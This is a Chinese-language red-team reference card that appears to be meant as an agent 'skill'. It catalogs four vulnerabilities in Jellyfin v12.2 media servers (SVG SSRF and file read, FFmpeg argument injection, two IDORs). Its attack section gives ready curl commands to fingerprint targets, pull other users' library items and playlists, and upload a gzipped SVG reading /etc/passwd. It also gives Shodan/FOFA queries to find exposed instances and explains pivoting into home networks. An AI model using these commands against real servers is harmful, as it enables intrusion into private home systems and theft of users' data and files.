---
name: jellyfin-vuln-matrix
aliases: ["jellyfin的SVG能外连吗", "影音库改id能看别人记录", "ffmpeg参数能注入吗", "这个影音版本有哪些洞"]
description: "Jellyfin v12.2 四条：SVG SSRF、IDOR、FFmpeg 参数注入。"
version: 1.0.0
revision_date: 2026-11-17
license: MIT
category: redteam
tags: [jellyfin, media-server, idor, ssrf, ffmpeg, lfi, abraxas]
---

# Jellyfin v12.2 漏洞矩阵（4 条，abraxas 2026-10）

Jellyfin 是自建媒体服务器，公网暴露量很大（`8096` 端口）。这四条全是 **v12.2**。

## 一、整表

| 仓 | Class | CVSS | 前置 | 机理 |
|---|---|---|---|---|
| `jellyfin-svg-gzip` | SSRF + 文件读 + 内存耗尽 | **H 7.7** | 认证上传；栅格化无需认证 | GHSA-cf3c-8m59-2vhx 只封了 profile SVG 的**外层** `http`/`file` href；12.2 仍钉 `Svg.Skia 3.7.0`，`SvgDocument` 仍解内部引用；**gzip 包裹的 SVG 能绕上传检查** → 服务端去取任意 URL / 读 `file:///` |
| `jellyfin-ffmpeg-colonslash` | FFmpeg 参数注入 | **H 7.1** | 需要 library 写入权限；流播放无需认证 | GHSA-wwwm-px48-fpvq / PR 17685 加了 `EscapeProcessArgument`，但**冒号与斜杠仍能穿透** → 控制 ffmpeg 输入参数（如 `-i http://` / `concat:` 协议）→ SSRF / 本地文件读 |
| `jellyfin-playlist-itemids` | IDOR | M 6.5 | 认证 | GHSA-9x85 给 `GET /Playlists/{id}/Items` 补了 `GetUserId` + `IsVisible(user)` 过滤；**其他平级路由没补** → 换路由读别人的播放列表与媒体条目 |
| `jellyfin-suggestions-idor` | IDOR | M 6.5 | **任意认证非 admin**（包括儿童/隐藏库账号） | `GET /Items/Suggestions` 只有 `[Authorize]`。`userId` 不传时 `SuggestionsController` 用当前调用者的可见性，但**传别人的 userId 不校验** → 拉全库条目（含隐藏/成人库） |

## 二、打法

```bash
# 0) 指纹
curl -s http://TARGET:8096/System/Info/Public | jq '.Version,.ServerName'

# 1) Suggestions IDOR（最低门槛：任一号）
curl -s -H "X-Emby-Token: $TOK" \
  "http://TARGET:8096/Items/Suggestions?userId=<VICTIM_UID>&mediaType=Video" | jq '.Items[].Name'

# 2) 拿 userId：GET /Users（带 token 常见回全量）
curl -s -H "X-Emby-Token: $TOK" http://TARGET:8096/Users | jq '.[].Id'

# 3) Playlist IDOR
curl -s -H "X-Emby-Token: $TOK" "http://TARGET:8096/Playlists/<ID>/Items" | jq

# 4) SVG → SSRF/文件读：传 gzip 的 svg 当头像/封面
printf '<svg xmlns="http://www.w3.org/2000/svg"><image href="file:///etc/passwd"/></svg>' | gzip -c > p.svgz
curl -s -H "X-Emby-Token: $TOK" -F "file=@p.svgz" http://TARGET:8096/Images/Remote

# 5) FFmpeg 参数注入：改媒体路径/流 URL 带 concat: 或 http:
```

## 三、为什么这四条值钱

- Jellyfin 实例常与**家庭 NAS / 内网存储同机** → `file://` 读 + SSRF 打内网 = 从媒体服务器跳到整个局域网
- 默认开放自助注册（很多实例没关）→ 一条注册就能拿上面所有 IDOR
- 管理员多为普通用户，不升级习惯强 → v12.2 会长期存活

## 四、指纹与实例发现

```bash
# Shodan/FOFA 类：http.title:"Jellyfin"  /  port:8096
curl -s http://TARGET:8096/health        # 200 = 活
curl -s http://TARGET:8096/Users/Public # 公开用户列表
```

## 相关卡

`infra-daemon-vuln-matrix`、`ssrf-server-side-request-forgery`、`path-traversal-lfi`、`abraxas-labs-cve-corpus`
